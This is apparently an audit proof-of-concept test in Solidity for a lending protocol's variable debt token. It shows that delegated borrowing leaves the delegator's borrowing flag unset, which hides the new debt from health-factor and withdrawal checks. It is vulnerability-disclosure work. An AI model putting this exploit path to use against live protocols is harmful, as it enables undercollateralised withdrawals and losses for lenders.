// SPDX-License-Identifier: agpl-3.0
pragma solidity 0.8.7;

import {VariableDebtToken} from '../../../contracts/protocol/tokenization/VariableDebtToken.sol';
import {IPool} from '../../../contracts/interfaces/IPool.sol';
import {IAaveIncentivesController} from '../../../contracts/interfaces/IAaveIncentivesController.sol';
import {IPoolAddressesProvider} from '../../../contracts/interfaces/IPoolAddressesProvider.sol';
import {DataTypes} from '../../../contracts/protocol/libraries/types/DataTypes.sol';
import {UserConfiguration} from '../../../contracts/protocol/libraries/configuration/UserConfiguration.sol';

interface IVm {
  function prank(address) external;
}

/// Proof that VariableDebtToken.mint derives its `isFirstBorrowing` return value
/// and its stored previous-index from `user` (the requestor / delegatee) rather
/// than `onBehalfOf` (the account the debt is actually minted to).
///
/// The test contract plays the role of the Pool so it can call the onlyPool mint.
contract ProofVariableDebtMintUsesRequestorState {
  using UserConfiguration for DataTypes.UserConfigurationMap;

  IVm constant vm = IVm(address(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D));

  uint256 constant RAY = 1e27;
  address constant DELEGATOR = address(0xD1);
  address constant DELEGATEE = address(0xD2);
  address constant UNDERLYING = address(0xAA);
  uint8 constant RESERVE_ID = 7;

  VariableDebtToken internal vdt;

  // --- minimal IPool surface the debt token actually touches ---
  function getAddressesProvider() external view returns (IPoolAddressesProvider) {
    return IPoolAddressesProvider(address(0));
  }

  function getReserveNormalizedVariableDebt(address) external pure returns (uint256) {
    return RAY;
  }

  // The delegator's user configuration, as the Pool would hold it.
  DataTypes.UserConfigurationMap internal delegatorConfig;

  function testIsFirstBorrowingReadsRequestorNotOnBehalfOf() external {
    vdt = new VariableDebtToken(IPool(address(this)));
    vdt.initialize(
      UNDERLYING,
      IAaveIncentivesController(address(0)),
      18,
      'variable debt',
      'vDebt',
      ''
    );

    // Delegator opens a credit line to the delegatee.
    vm.prank(DELEGATOR);
    vdt.approveDelegation(DELEGATEE, 1_000_000e18);

    // --- Step 1: the delegatee borrows for THEMSELVES. ---
    (bool firstForDelegatee, ) = vdt.mint(DELEGATEE, DELEGATEE, 100e18, RAY);
    require(firstForDelegatee, 'delegatee should be a first-time borrower');
    require(vdt.scaledBalanceOf(DELEGATEE) == 100e18, 'delegatee debt not minted');

    // The delegator has no debt and no borrowing flag yet.
    require(vdt.scaledBalanceOf(DELEGATOR) == 0, 'delegator unexpectedly has debt');
    require(!delegatorConfig.isBorrowing(RESERVE_ID), 'borrowing flag already set');

    // --- Step 2: the delegatee borrows ON BEHALF OF the delegator. ---
    (bool firstForDelegator, ) = vdt.mint(DELEGATEE, DELEGATOR, 50e18, RAY);

    // The debt really is the delegator's now.
    require(vdt.scaledBalanceOf(DELEGATOR) == 50e18, 'delegator debt not minted');

    // But the flag mint() hands back is computed from the DELEGATEE's balance,
    // which is non-zero, so it reports "not a first borrowing" for an account
    // that just took on its very first debt.
    require(!firstForDelegator, 'returned true - no divergence to exploit');

    // BorrowLogic.executeBorrow only sets the borrowing bit when that flag is
    // true, so replaying its logic leaves the delegator's bit clear.
    if (firstForDelegator) {
      delegatorConfig.setBorrowing(RESERVE_ID, true);
    }
    require(
      !delegatorConfig.isBorrowing(RESERVE_ID),
      'borrowing flag got set - no divergence'
    );

    // Consequence: GenericLogic.calculateUserAccountData skips any reserve where
    // isUsingAsCollateralOrBorrowing is false, so this 50e18 of real debt is
    // invisible to the health factor, and SupplyLogic.executeWithdraw skips
    // validateHFAndLtv entirely because isBorrowingAny() is false.
    require(
      !delegatorConfig.isUsingAsCollateralOrBorrowing(RESERVE_ID),
      'reserve would still be scanned'
    );
    require(!delegatorConfig.isBorrowingAny(), 'isBorrowingAny would still gate withdraw');

    // Secondary defect: the previous-index snapshot is written for the requestor,
    // never for the account that received the debt.
    require(vdt.getPreviousIndex(DELEGATOR) == 0, 'onBehalfOf index was recorded');
    require(vdt.getPreviousIndex(DELEGATEE) == RAY, 'requestor index was not clobbered');
  }
}
